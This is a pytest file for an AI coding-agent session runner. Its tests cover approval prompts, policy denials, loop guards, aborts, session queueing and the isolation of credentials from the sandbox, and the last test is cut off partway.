# SPDX-License-Identifier: MPL-2.0
"""The session run loop with a fake engine pipe speaking Pi's RPC protocol
(the real PiEngine adapter is exercised; no Docker)."""
import asyncio
import re
import base64
import pathlib
import json
import os

import pytest

from code_runner import config
from code_runner.engine import PiEngine
from code_runner.sessions import Manager

from conftest import make_repo, requires_git

pytestmark = requires_git

MODELS = [{"id": "eri-nothink"}, {"id": "eri-high"}]


def tool_start(i, name, args):
    return {"type": "tool_execution_start", "toolCallId": i, "toolName": name, "args": args}


def tool_end(i, name, text="ok", err=False):
    return {"type": "tool_execution_end", "toolCallId": i, "toolName": name,
            "result": {"content": [{"type": "text", "text": text}]}, "isError": err}


def text(d):
    return {"type": "message_update", "assistantMessageEvent": {"type": "text_delta", "delta": d}}


def llm_end(error=None):
    msg = {"role": "assistant", "usage": {"input": 10, "output": 5, "cacheRead": 3}}
    if error:
        msg["errorMessage"] = error
    return {"type": "message_end", "message": msg}


def policy(i, tool, args):
    return {"type": "extension_ui_request", "id": i, "method": "input", "title": "eri.policy",
            "placeholder": json.dumps({"tool": tool, "args": args})}


SETTLED = {"type": "agent_settled"}


class ScriptPipe:
    """Segment 0 is pushed on `prompt`; segment n+1 after each policy answer.
    Optional `on_answer(answer)` lets a test make the script react."""

    def __init__(self, segments, write=None):
        self.segments = list(segments)
        self.sent = []
        self.answers = []
        self.q = asyncio.Queue()
        self.stopped = False
        self.write = write or (lambda: None)

    def push_next(self):
        if self.segments:
            seg = self.segments.pop(0)
            if callable(seg):
                seg = seg(self)
            for ev in seg:
                self.q.put_nowait(json.dumps(ev).encode() + b"\n")

    async def send(self, obj):
        self.sent.append(obj)
        t = obj.get("type")
        if t == "prompt":
            self.push_next()
        elif t == "extension_ui_response":
            self.answers.append(json.loads(obj["value"]) if "value" in obj else obj)
            self.push_next()
        elif t == "abort":
            self.q.put_nowait(json.dumps(SETTLED).encode() + b"\n")

    async def readline(self):
        return await self.q.get()

    async def stop(self, s=None):
        self.stopped = True


def manager_with(pipes):
    m = Manager()
    made = []

    async def factory(sess, run_no, model):
        p = pipes.pop(0)
        made.append((run_no, model, p))
        return PiEngine(p)

    m.engine_factory = factory
    m.made = made
    return m


async def until(sess, typ, timeout=5.0, **match):
    t0 = asyncio.get_running_loop().time()
    while asyncio.get_running_loop().time() - t0 < timeout:
        for e in sess.events:
            if e["type"] == typ and all(e.get(k) == v for k, v in match.items()):
                return e
        await asyncio.sleep(0.01)
    raise AssertionError(f"no {typ} {match} in {[e['type'] for e in sess.events]}")


async def finished_run(sess):
    await until(sess, "done")
    await sess.task_handle


def types(sess):
    return [e["type"] for e in sess.events]


def test_simple_run_maps_events(env):
    def seg_after_policy(pipe):
        # the agent writes a file while the tool runs
        with open(os.path.join(env["root"], "demo", "hello.py"), "w") as f:
            f.write("print('hi')\n")
        return [tool_start("c1", "write", {"path": "/work/hello.py", "content": "print('hi')\n"}),
                tool_end("c1", "write"), llm_end(), text("Fatto: "), text("creato hello.py."), SETTLED]

    pipe = ScriptPipe([[text("Creo il file."), llm_end(), policy("q1", "write", {"path": "/work/hello.py"})],
                       seg_after_policy])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "Create hello.py", "eri-nothink", MODELS, slug="demo")
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    assert pipe.answers == [{"allow": True}]
    done = [e for e in sess.events if e["type"] == "done"][0]
    assert done["status"] == "ok" and done["text"] == "Fatto: creato hello.py."
    assert [f["path"] for f in done["files"]] == ["hello.py"]
    steps = [e["step"] for e in sess.events if e["type"] == "step"]
    assert steps[0] == {"id": steps[0]["id"], "kind": "text", "text": "Creo il file."}
    assert steps[1]["kind"] == "tool" and steps[1]["status"] == "running" and steps[1]["args"] == "/work/hello.py"
    assert steps[2]["status"] == "ok" and "content" not in json.dumps(steps[2])
    fc = [e for e in sess.events if e["type"] == "file_changed"][0]
    assert fc["path"] == "hello.py" and fc["added"] == 1
    assert sess.usage == {"llm_calls": 2, "input": 20, "output": 10, "cache_read": 6}
    assert sess.status == "idle" and pipe.stopped
    assert types(sess)[:3] == ["created", "user_message", "status"]
    # the log survives a restart, active sessions are marked interrupted
    m2 = Manager()
    asyncio.run(_load(m2))
    # the ephemeral activity events (SPEC §90) are not in the log, and the seq
    # jumps past any seq a client may have seen
    loaded = m2.sessions[sess.id]
    assert "activity" not in [e["type"] for e in loaded.events]
    assert loaded.seq > sess.seq


async def _load(m):
    m.load_all()


@pytest.mark.parametrize("approved", [True, False])
def test_approval_roundtrip(env, approved):
    # Classic (SPEC §25.22) asks a risky action; a workspace-scoped one (an
    # install in the internal regime) is local work and runs without a tap
    pipe = ScriptPipe([[policy("q1", "bash", {"command": "npm publish"})],
                       [llm_end(), text("ok"), SETTLED]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "Publish it", "eri-nothink", MODELS, slug="demo")
        pend = await until(sess, "approval_pending")
        assert pend["reason"] == "package publish" and pend["args"] == "npm publish"
        assert sess.status == "waiting_approval"
        assert await m.resolve_approval(sess.id, pend["request_id"], approved)
        assert not await m.resolve_approval(sess.id, pend["request_id"], approved)   # single use
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    assert pipe.answers[0]["allow"] is approved
    if not approved:
        assert "Not approved" in pipe.answers[0]["reason"]
    res = [e for e in sess.events if e["type"] == "approval_resolved"][0]
    assert res["approved"] is approved


def test_approval_timeout_denies(env, monkeypatch):
    monkeypatch.setenv("CODE_APPROVAL_TIMEOUT_S", "0.2")
    config.reset()
    pipe = ScriptPipe([[policy("q1", "bash", {"command": "npm publish"})], [SETTLED]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("alice", "new", "x", "eri-nothink", MODELS, slug="demo")
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    assert pipe.answers[0]["allow"] is False
    assert [e for e in sess.events if e["type"] == "approval_resolved"][0]["reason"] == "no answer in time"


def test_policy_deny_is_immediate(env):
    pipe = ScriptPipe([[policy("q1", "bash", {"command": "docker ps"})], [SETTLED]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug="demo")
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    assert pipe.answers[0]["allow"] is False and "Blocked by policy" in pipe.answers[0]["reason"]
    assert "approval_pending" not in types(sess)


def test_loop_guard_on_unchanged_tree_terminates(env):
    q = lambda i: policy(f"q{i}", "bash", {"command": "pytest -q"})  # noqa: E731
    segs = [[q(1)]] + [[tool_start(f"c{i}", "bash", {"command": "pytest -q"}),
                        tool_end(f"c{i}", "bash", "1 failed"), q(i + 1)] for i in range(1, 4)] + [[SETTLED]]
    pipe = ScriptPipe(segs)
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug="demo")
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    assert [a["allow"] for a in pipe.answers] == [True, True, False, False]
    assert "workspace has not changed" in pipe.answers[2]["reason"]
    assert pipe.answers[3].get("terminate") is True
    assert [e for e in sess.events if e["type"] == "done"][0]["status"] == "loop"
    loops = [e["step"] for e in sess.events if e["type"] == "step" and e["step"]["kind"] == "loop_detected"]
    assert loops[-1]["count"] == 4


def test_loop_guard_allows_reruns_after_edits(env):
    def edit_then(i):
        def seg(pipe):
            with open(os.path.join(env["root"], "demo", "f.py"), "w") as f:
                f.write(f"x = {i}\n")
            return [tool_start(f"c{i}", "bash", {"command": "pytest -q"}), tool_end(f"c{i}", "bash"),
                    policy(f"q{i + 1}", "bash", {"command": "pytest -q"})]
        return seg

    pipe = ScriptPipe([[policy("q1", "bash", {"command": "pytest -q"})]] + [edit_then(i) for i in range(1, 6)]
                      + [[SETTLED]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug="demo")
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    assert all(a["allow"] for a in pipe.answers)
    assert [e for e in sess.events if e["type"] == "done"][0]["status"] == "ok"


def test_abort_and_planner_phases(env):
    pipe = ScriptPipe([[text("1. read\n2. fix"), llm_end(), SETTLED],
                       [policy("q1", "write", {"path": "a.py"})], [SETTLED]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "Fix it", "eri-nothink", MODELS, slug="demo",
                              planner_model="eri-high")
        await finished_run(sess)
        return sess

    asyncio.run(go())
    run_no, first_model, _ = m.made[0]
    assert first_model == "eri-high"
    prompts = [o for o in pipe.sent if o["type"] in ("prompt", "set_model")]
    assert prompts[0]["message"].startswith("[Planning phase]")
    assert prompts[1] == {"id": "set_model", "type": "set_model", "provider": "eri", "modelId": "eri-nothink"}
    assert prompts[2]["message"].startswith("Now carry out the plan")
    assert pipe.answers[0] == {"allow": True}           # writes allowed in the execute phase


def test_planning_phase_blocks_writes(env):
    pipe = ScriptPipe([[policy("q1", "edit", {"path": "a.py"})], [SETTLED], [SETTLED]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "Fix", "eri-nothink", MODELS, slug="demo", planner_model="eri-high")
        await finished_run(sess)

    asyncio.run(go())
    assert pipe.answers[0]["allow"] is False and "Planning phase" in pipe.answers[0]["reason"]


def test_abort_running(env):
    pipe = ScriptPipe([[text("working")]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug="demo")
        await until(sess, "text_delta")
        await m.abort(sess.id)
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    assert [e for e in sess.events if e["type"] == "done"][0]["status"] == "aborted"
    assert {"id": "abort", "type": "abort"} in pipe.sent


def test_stop_during_streaming_emits_stopped_event(env):
    """Stop during streaming: after the abort, the script emits an llm_end
    with errorMessage. The done event has status "aborted", no error_code,
    no error, has stopped_by == "user", and a stopped event was emitted."""
    # llm_end with error after abort is triggered by the test calling abort()
    pipe = ScriptPipe([[text("streaming text")]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug="demo")
        await until(sess, "text_delta")
        await m.abort(sess.id)
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    done = [e for e in sess.events if e["type"] == "done"][0]
    assert done["status"] == "aborted"
    assert done.get("error_code") is None
    assert done.get("error") is None
    assert done.get("stopped_by") == "user"
    assert sess.error_code is None
    assert sess.error is None
    stopped = [e for e in sess.events if e["type"] == "stopped"]
    assert len(stopped) == 1
    assert stopped[0]["by"] == "user"




class AbortingPipe(ScriptPipe):
    """What Pi really does on `abort`: the running bash fails, the streaming
    call ends with «Request aborted», then the agent settles."""

    async def send(self, obj):
        if obj.get("type") == "abort":
            self.sent.append(obj)
            for ev in (tool_end("b1", "bash", "Command aborted", err=True), llm_end(error="Request aborted"),
                       SETTLED):
                self.q.put_nowait(json.dumps(ev).encode() + b"\n")
            return
        await super().send(obj)


@pytest.mark.parametrize("perm", ["ask", "auto"])
def test_stop_during_bash_is_not_a_model_error_nor_an_auto_failure(env, perm):
    pipe = AbortingPipe([[text("installing"), tool_start("b1", "bash", {"command": "pip install x"})]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug="demo",
                              permission_mode=perm)
        for _ in range(500):
            if any(e["type"] == "step" and e["step"].get("id") == "b1" for e in sess.events):
                break
            await asyncio.sleep(0.01)
        await m.abort(sess.id)
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    done = [e for e in sess.events if e["type"] == "done"][0]
    assert done["status"] == "aborted" and done.get("stopped_by") == "user"
    assert "error_code" not in done and "error" not in done
    assert sess.public()["error"] is None and sess.public()["resumable"]
    ends = [e["step"] for e in sess.events if e["type"] == "step" and e["step"].get("id") == "b1"
            and e["step"].get("status") != "running"]
    assert ends and ends[-1]["interrupted"] is True and ends[-1]["error"] == "interrupted"
    if perm == "auto":
        assert int(sess.auto["used"]["failures"]) == 0


def test_runner_timeout_keeps_its_code_despite_request_aborted(env, monkeypatch):
    monkeypatch.setenv("CODE_WALL_S", "1")
    config.reset()
    pipe = AbortingPipe([[text("working"), tool_start("b1", "bash", {"command": "sleep 99"})]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug="demo")
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    config.reset()
    done = [e for e in sess.events if e["type"] == "done"][0]
    assert done["status"] == "timeout" and done.get("error_code") == "budget.wall"
    assert "stopped_by" not in done


def test_provider_error_without_stop_keeps_error_code(env):
    """A provider error WITHOUT a stop (llm_end with errorMessage like
    "500 Internal Server Error", then run_end without text) → outcome "error"
    with error_code "model.error" (unchanged behaviour)."""
    pipe = ScriptPipe([[llm_end(error="500 Internal Server Error"), SETTLED]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug="demo")
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    done = [e for e in sess.events if e["type"] == "done"][0]
    assert done["status"] == "error"
    assert done.get("error_code") == "model.error"
    assert "500" in done.get("error", "")
    assert done.get("stopped_by") is None


def test_on_llm_abort_requested_doesnt_report_error_activity(env):
    """_on_llm with abort_requested and phase "error" does not set activity
    "model_error"."""
    pipe = ScriptPipe([[text("work")]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug="demo")
        await until(sess, "text_delta")
        await m.abort(sess.id)
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    activities = [e for e in sess.events if e["type"] == "activity"]
    # should not have a "model_error" activity when abort is requested
    assert not any(a.get("phase") == "model_error" for a in activities)


def test_gpu_slot_queues_second_session(env):
    p1 = ScriptPipe([[text("a")]])
    p2 = ScriptPipe([[text("b"), SETTLED]])
    m = manager_with([p1, p2])

    async def go():
        s1 = await m.create("owner", "new", "one", "eri-nothink", MODELS, slug="one")
        await until(s1, "text_delta")
        s2 = await m.create("owner", "new", "two", "eri-nothink", MODELS, slug="two")
        q = await until(s2, "status", status="queued")
        assert q["position"] == 1 and m.slot.state()["active"] == [s1.id]
        p1.q.put_nowait(json.dumps(SETTLED).encode() + b"\n")
        await finished_run(s1)
        await finished_run(s2)
        return s2

    s2 = asyncio.run(go())
    assert [e for e in s2.events if e["type"] == "done"][0]["status"] == "ok"
    assert m.slot.state() == {"size": 1, "active": [], "waiting": []}


def test_follow_up_image_reaches_engine_directly(env):
    """SPEC: a follow-up's attached image reaches the model the same way a
    fresh message's does, via the engine's own `images` field — not only
    through a note asking the model to call its own read tool (2026-11-02
    incident: a busy mid-task model skipped that call and hallucinated
    unrelated content instead of looking at the screenshot)."""
    models = [{"id": "eri-nothink"}, {"id": "eri-high", "vision": True}]
    pipe = ScriptPipe([[text("a")]])
    m = manager_with([pipe])
    png = b"\x89PNG-fake-bytes-for-test"

    async def go():
        sess = await m.create("owner", "new", "x", "eri-high", models, slug="demo")
        await until(sess, "text_delta")
        m.store_file(sess.id, "shot.png", png)
        await m.submit(sess.id, "Mi e ri", delivery="follow_up", attachments=["shot.png"])
        # end the run: the fake pipe only auto-advances on "prompt"/answers,
        # not on "follow_up" (Pi would keep streaming the turn in progress)
        pipe.q.put_nowait(json.dumps(SETTLED).encode() + b"\n")
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    follow_ups = [s for s in pipe.sent if s.get("type") == "follow_up"]
    assert len(follow_ups) == 1
    fu = follow_ups[0]
    assert "shot.png" in fu["message"] and "sent directly to you" in fu["message"]
    assert "read tool" not in fu["message"]
    assert fu.get("images") == [{"data": base64.b64encode(png).decode("ascii"), "mimeType": "image/png"}]


def test_follow_up_message_starts_new_run_and_finish_keep(env):
    make_repo(env["root"] / "repo")
    p1 = ScriptPipe([[text("one"), SETTLED]])

    def change(pipe):
        wt = [d for d in os.listdir(env["root"]) if d.startswith("wt-code-")][0]
        with open(os.path.join(env["root"], wt, "app.py"), "w") as f:
            f.write("x = 99\n")
        return [text("two"), SETTLED]

    p2 = ScriptPipe([change])
    m = manager_with([p1, p2])

    async def go():
        sess = await m.create("owner", "worktree", "Change x", "eri-nothink", MODELS, path="repo")
        await finished_run(sess)
        await m.submit(sess.id, "now set x to 99")
        await until(sess, "done", status="ok")
        await sess.task_handle
        assert len([e for e in sess.events if e["type"] == "done"]) == 2
        out = await m.finish(sess.id, "keep")
        return sess, out

    sess, out = asyncio.run(go())
    assert [r for r, _, _ in m.made] == [1, 2]
    assert out["commit"] and out["branch"].startswith("eri/code/change-x-")
    assert sess.status == "finished" and not os.path.exists(sess.ws.path)
    with pytest.raises(RuntimeError):
        asyncio.run(m.finish(sess.id, "discard"))


def test_finish_pr_requires_token_and_github(env):
    pipe = ScriptPipe([[SETTLED]])
    m = manager_with([pipe])
    make_repo(env["root"] / "repo")

    async def go():
        sess = await m.create("owner", "worktree", "x", "eri-nothink", MODELS, path="repo")
        await finished_run(sess)
        with pytest.raises(ValueError, match="token"):
            await m.finish(sess.id, "pr")
        sess2 = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug="n", start=False)
        with pytest.raises(ValueError, match="worktree"):
            await m.finish(sess2.id, "pr")

    asyncio.run(go())


def test_unknown_model_refused(env):
    m = manager_with([])
    with pytest.raises(ValueError):
        asyncio.run(m.create("owner", "new", "x", "gpt-x", MODELS, slug="demo"))
    assert not os.path.exists(env["root"] / "demo")


def test_delete_direct_requires_finish(env):
    (env["root"] / "notes").mkdir()
    (env["root"] / "notes" / "a.txt").write_text("1")
    m = manager_with([])

    async def go():
        sess = await m.create("owner", "direct", "x", "eri-nothink", MODELS, path="notes", start=False)
        with pytest.raises(RuntimeError):
            await m.delete(sess.id)
        await m.finish(sess.id, "keep")
        await m.delete(sess.id)
        return sess

    asyncio.run(go())
    assert (env["root"] / "notes" / "a.txt").read_text() == "1"


LONG_TASK = ("Aggiungi slugify(s) in src/textutil.py: minuscole, parole unite da trattini, accenti tolti "
             "(«Perché sì» → «perche-si»).\n\n" + "\n".join(f"- passo {i}: verifica ancora i casi limite ✓ ü ß 漢字"
                                                     for i in range(20))
             + "\nPoi esegui: pip install python-slugify (solo per confronto) e infine python -m pytest -q")


def test_long_multiline_unicode_task_reaches_the_agent_whole(env):
    assert len(LONG_TASK) > 500 and "\n" in LONG_TASK
    pipe = ScriptPipe([[text("ok"), llm_end(), SETTLED]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "new", LONG_TASK, "eri-nothink", MODELS, slug="demo-long")
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    prompt = [o for o in pipe.sent if o["type"] == "prompt"][0]
    assert prompt["message"] == LONG_TASK
    assert [e for e in sess.events if e["type"] == "user_message"][0]["text"] == LONG_TASK
    assert sess.task == LONG_TASK and len(sess.title) <= 80


def test_session_without_task_waits_then_first_message_is_the_task(env):
    """SPEC §28.5: the worktree is ready at once, nothing runs until the first
    message; that message becomes task and title, with its project context."""
    make_repo(env["root"] / "repo")
    pipe = ScriptPipe([[text("ok"), SETTLED]])
    m = manager_with([pipe])

    async def go():
        sess = await m.create("owner", "worktree", "", "eri-nothink", MODELS, path="repo")
        ready = sess.public()
        assert sess.status == "idle" and os.path.isdir(sess.ws.path)
        assert sess.ws.branch.startswith("eri/code/session-")
        assert types(sess) == ["created"] and not m.made
        await m.submit(sess.id, "Aggiungi i test", context="## Project notes\nx", context_info={"doc": True})
        await finished_run(sess)
        return sess, ready

    sess, ready = asyncio.run(go())
    assert ready["awaiting_first_message"] is True
    assert sess.task == "Aggiungi i test" and sess.title == "Aggiungi i test"
    assert sess.public()["awaiting_first_message"] is False
    assert types(sess)[:3] == ["created", "context", "user_message"]
    prompt = [x for x in pipe.sent if x.get("type") == "prompt"][0]["message"]
    assert "Project notes" in prompt and prompt.rstrip().endswith("Aggiungi i test")


def test_context_of_a_later_message_is_ignored(env):
    pipe1, pipe2 = ScriptPipe([[text("one"), SETTLED]]), ScriptPipe([[text("two"), SETTLED]])
    m = manager_with([pipe1, pipe2])

    async def go():
        sess = await m.create("owner", "new", "Create x", "eri-nothink", MODELS, slug="demo2")
        await finished_run(sess)
        await m.submit(sess.id, "again", context="IGNORED")
        await until(sess, "done", status="ok")
        await sess.task_handle
        return sess

    sess = asyncio.run(go())
    assert sess.task == "Create x" and "context" not in types(sess)


# ── full access wiring (SPEC §83) ──────────────────────────────────────
def test_mcp_config():
    from code_runner import sessions as S
    s = config.Settings(mcp_brain_url="http://b:8767/mcp",
                        mcp_coding_url="http://c:8768/mcp")
    m = S._mcp_config(s, "http://code-egress:8080/v1", "ecs1.sess.tok")
    # remote servers: through the egress proxy, with the SESSION token only
    # (the proxy adds the real MCP bearer, SPEC §83.3)
    assert m["mcpServers"]["eri-brain"]["url"] == "http://code-egress:8080/mcp/eri-brain"
    assert m["mcpServers"]["eri-brain"]["headers"]["Authorization"] == "Bearer ecs1.sess.tok"
    assert m["mcpServers"]["eri-coding"]["url"] == "http://code-egress:8080/mcp/eri-coding"
    assert "8767" not in json.dumps(m) and "8768" not in json.dumps(m)
    assert "agentmemory" not in m["mcpServers"]
    assert "context7" in m["mcpServers"]
    # codegraph: local stdio server of the sandbox image (same package as the host)
    cg = m["mcpServers"]["codegraph"]
    assert cg["command"] == "/usr/local/bin/codegraph" and cg["args"] == ["serve", "--mcp"]
    # no token, no URLs: the anonymous context7 and the local codegraph are wired
    m2 = S._mcp_config(config.Settings())
    assert set(m2["mcpServers"]) == {"context7", "codegraph"}


def test_extra_files(tmp_path):
    from code_runner import sessions as S
    d = tmp_path / "extra"
    d.mkdir()
    (d / "AGENTS.md").write_text("ctx")
    (d / "models.json").write_text("EVIL")              # engine file: refused
    (d / "bin").mkdir()
    (d / "bin" / "x").write_bytes(b"\x00\x01")          # binary: skipped
    assert S._extra_files(str(d)) == {"AGENTS.md": "ctx"}
    assert S._extra_files("") == {}
    assert S._extra_files("/nonexistent") == {}


def test_network_ok_regimes(env, monkeypatch):
    import asyncio
    from code_runner import sandbox

    async def fake(argv, timeout=60.0):
        return {"rc": 0, "out": "true\n", "err": ""}

    monkeypatch.setattr(sandbox, "exec_cmd", fake)
    s = config.settings()                               # default regime
    assert asyncio.run(sandbox.network_ok(s)) is True   # internal -> ok
    import dataclasses
    assert asyncio.run(sandbox.network_ok(dataclasses.replace(s, full_access=True))) is False

    async def missing(argv, timeout=60.0):
        return {"rc": 1, "out": "", "err": "no network"}

    monkeypatch.setattr(sandbox, "exec_cmd", missing)
    assert asyncio.run(sandbox.network_ok(s)) is None

def test_full_access_owner_guard(env, monkeypatch):
    """SPEC §83.3: the scoped credentials are personal — a session of another
    profile must never inherit them."""
    import dataclasses
    from code_runner import sandbox
    monkeypatch.setenv("CODE_FULL_ACCESS", "1")
    config.reset()
    monkeypatch.setattr(sandbox, "network_ok", lambda s: _net())
    m = Manager()

    async def _net():
        return True

    async def go(ownerid):
        try:
            await m.create(ownerid, "new", "task", "eri-nothink", MODELS, slug=f"dg-{ownerid}")
            return "ok"
        except PermissionError as e:
            return e

    e = asyncio.run(go("bob"))
    assert isinstance(e, PermissionError) and "owner" in str(e)
    assert asyncio.run(go("owner")) == "ok"


def test_full_access_with_actor_owner(env, monkeypatch):
    """Full-access owner with actor == owner should be accepted for work space sessions."""
    from code_runner import sandbox
    monkeypatch.setenv("CODE_FULL_ACCESS", "1")
    config.reset()
    monkeypatch.setattr(sandbox, "network_ok", lambda s: _net())
    m = Manager()

    async def _net():
        return True

    async def go(owner, actor):
        try:
            await m.create(owner, "new", "task", "eri-nothink", MODELS, slug=f"fa-actor-{owner}",
                          actor=actor)
            return "ok"
        except PermissionError as e:
            return e

    # actor == full-access owner, work scope owner
    e = asyncio.run(go("w-test1", "owner"))
    assert e == "ok", f"expected ok but got {e}"


def test_full_access_with_different_actor(env, monkeypatch):
    """Full-access with different actor should be refused."""
    from code_runner import sandbox
    from code_runner.sessions import FullAccessDenied
    monkeypatch.setenv("CODE_FULL_ACCESS", "1")
    config.reset()
    monkeypatch.setattr(sandbox, "network_ok", lambda s: _net())
    m = Manager()

    async def _net():
        return True

    async def go(owner, actor):
        try:
            await m.create(owner, "new", "task", "eri-nothink", MODELS, slug=f"fa-actor-bad",
                          actor=actor)
            return "ok"
        except FullAccessDenied as e:
            return e

    # different actor (not the full-access owner)
    e = asyncio.run(go("w-test2", "alice"))
    assert isinstance(e, FullAccessDenied), f"expected FullAccessDenied but got {type(e)}: {e}"


def test_full_access_work_scope_no_actor(env, monkeypatch):
    """Full-access with work scope owner and no actor should be refused."""
    from code_runner import sandbox
    from code_runner.sessions import FullAccessDenied
    monkeypatch.setenv("CODE_FULL_ACCESS", "1")
    config.reset()
    monkeypatch.setattr(sandbox, "network_ok", lambda s: _net())
    m = Manager()

    async def _net():
        return True

    async def go(owner):
        try:
            await m.create(owner, "new", "task", "eri-nothink", MODELS, slug=f"fa-no-actor")
            return "ok"
        except FullAccessDenied as e:
            return e

    # work scope owner without actor (falls back to owner, which is not the full-access owner)
    e = asyncio.run(go("w-test3"))
    assert isinstance(e, FullAccessDenied), f"expected FullAccessDenied but got {type(e)}: {e}"


# ── review fixes (PR #301): no credential in the sandbox, exfil guard ──
GH_SECRET = "ghp_runner_side_only_0123456789"
MCP_SECRET = "mcp_proxy_side_only_0123456789"


@pytest.fixture
def full_env(env, tmp_path, monkeypatch):
    sec = tmp_path / "secrets"
    sec.mkdir()
    (sec / "gh").write_text(GH_SECRET)
    (sec / "mcp").write_text(MCP_SECRET)
    for k, v in {"CODE_FULL_ACCESS": "1", "CODE_GITHUB_TOKEN_FILE": str(sec / "gh"),
                 "CODE_MCP_TOKEN_FILE": str(sec / "mcp"),
                 "CODE_MCP_BRAIN_URL": "http://eri-brain-mcp:8767/mcp",
                 "CODE_MCP_CODING_URL": "http://eri-coding:8768/mcp",
                 "CODE_GITHUB_USER_NAME": "Alice", "CODE_GITHUB_USER_EMAIL": "e@x", "CODE_HOST_DEFAULT_ON": "0"}.items():
        monkeypatch.setenv(k, v)
    config.reset()
    yield env
    config.reset()


def test_full_access_credentials_never_in_sandbox(full_env, monkeypatch):
    """SPEC §83.3: neither the GitHub token nor the MCP bearer is written into
    the agent dir or passed in the container env/argv; the MCP servers are
    reached through the egress proxy with the session token."""
    from code_runner import sandbox, tokens

    started = []

    class FakePipe:
        def __init__(self, argv, name):
            started.append(argv)

        async def start(self):
            return None

    monkeypatch.setattr(sandbox, "Pipe", FakePipe)
    m = manager_with([ScriptPipe([[SETTLED]])])

    async def go():
        sess = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug="fa-creds")
        await finished_run(sess)
        await m._docker_engine(sess, 2, "eri-nothink")
        return sess

    sess = asyncio.run(go())
    agent = os.path.join(m._dir(sess.id), "agent")
    blob = ""
    for root, _dirs, files in os.walk(agent):
        for n in files:
            with open(os.path.join(root, n), encoding="utf-8", errors="replace") as f:
                blob += f.read()
    assert blob and GH_SECRET not in blob and MCP_SECRET not in blob
    assert not os.path.exists(os.path.join(agent, ".git-creds"))
    argv = " ".join(started[0])
    assert GH_SECRET not in argv and MCP_SECRET not in argv
    with open(os.path.join(agent, "mcp-adapter.json")) as f:
        mcp = json.load(f)["mcpServers"]
    brain = mcp["eri-brain"]
    assert brain["url"].endswith("/mcp/eri-brain") and "8767" not in brain["url"]
    claims = tokens.verify(config.settings().egress_key, brain["headers"]["Authorization"][7:])
    assert claims and claims["sid"] == sess.id and claims.get("mcp") == 1
    with open(os.path.join(agent, "gitconfig")) as f:
        gc = f.read()
    assert "credential" not in gc and "name = Alice" in gc


@pytest.mark.parametrize("guarded", [False, True])
@pytest.mark.parametrize("untrusted", [False, True])
def test_untrusted_session_gets_no_mcp_claim_and_no_mcp_config(full_env, monkeypatch, guarded, untrusted):
    """An `untrusted` session (meta flag) is minted NO mcp/brain/scope claim, has no MCP token of its own and no MCP
    server in its agent dir, even with full access and both MCP URLs configured; an ordinary session still has them."""
    from code_runner import mcp_ctl, sandbox, tokens

    class FakePipe:
        def __init__(self, argv, name):
            pass

        async def start(self):
            return None

    monkeypatch.setattr(sandbox, "Pipe", FakePipe)
    monkeypatch.setattr(mcp_ctl, "active", lambda s: guarded)
    m = manager_with([ScriptPipe([[SETTLED]])])

    async def go():
        sess = await m.create("owner", "new", "x", "eri-nothink", MODELS, slug=f"unt-{int(guarded)}{int(untrusted)}",
                              meta={"untrusted": True} if untrusted else {})
        await finished_run(sess)
        await m._docker_engine(sess, 2, "eri-nothink")
        return sess

    sess = asyncio.run(go())
    agent = os.path.join(m._dir(sess.id), "agent")
    key = config.settings().egress_key
    claims = []
    for root, _dirs, files in os.walk(agent):
        for n in files:
            with open(os.path.join(root, n), encoding="utf-8", errors="replace") as f:
                for tok in set(re.findall(r"ecs1\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+", f.read())):
                    c = tokens.verify(key, tok)
                    if c:
                        claims.append(c)
    assert claims
    has_mcp = any(c.get("mcp") for c in claims)
    assert has_mcp is (not untrusted)
    if untrusted:
        assert not any(c.get(k) for c in claims for k in ("mcp", "brain", "scope"))
        assert sess.mcp_sid == ""
        assert not os.path.exists(os.path.join(agent, "mcp-adapter.json"))
    else:
        assert os.path.exists(os.path.join(agent, "mcp-adapter.json"))


def _fa_run(segments, task="research"):
    pipe = ScriptPipe(segments)
    return pipe, manager_with([pipe])


def test_full_access_research_is_tap_free(full_env):
    """Without private reads: web search, page fetches, public docs (context7)
    and normal coding commands never reach the phone."""
    pipe, m = _fa_run([[policy("q1", "web_search", {"query": "pi coding agent"})],
                       [policy("q2", "fetch_content", {"url": "https://example.com/a"})],
                       [policy("q3", "context7_get-library-docs", {"id": "/fastapi/fastapi"})],
                       [policy("q4", "bash", {"command": "python3 -m pytest -q"})],
                       [llm_end(), text("ok"), SETTLED]])

    async def go():
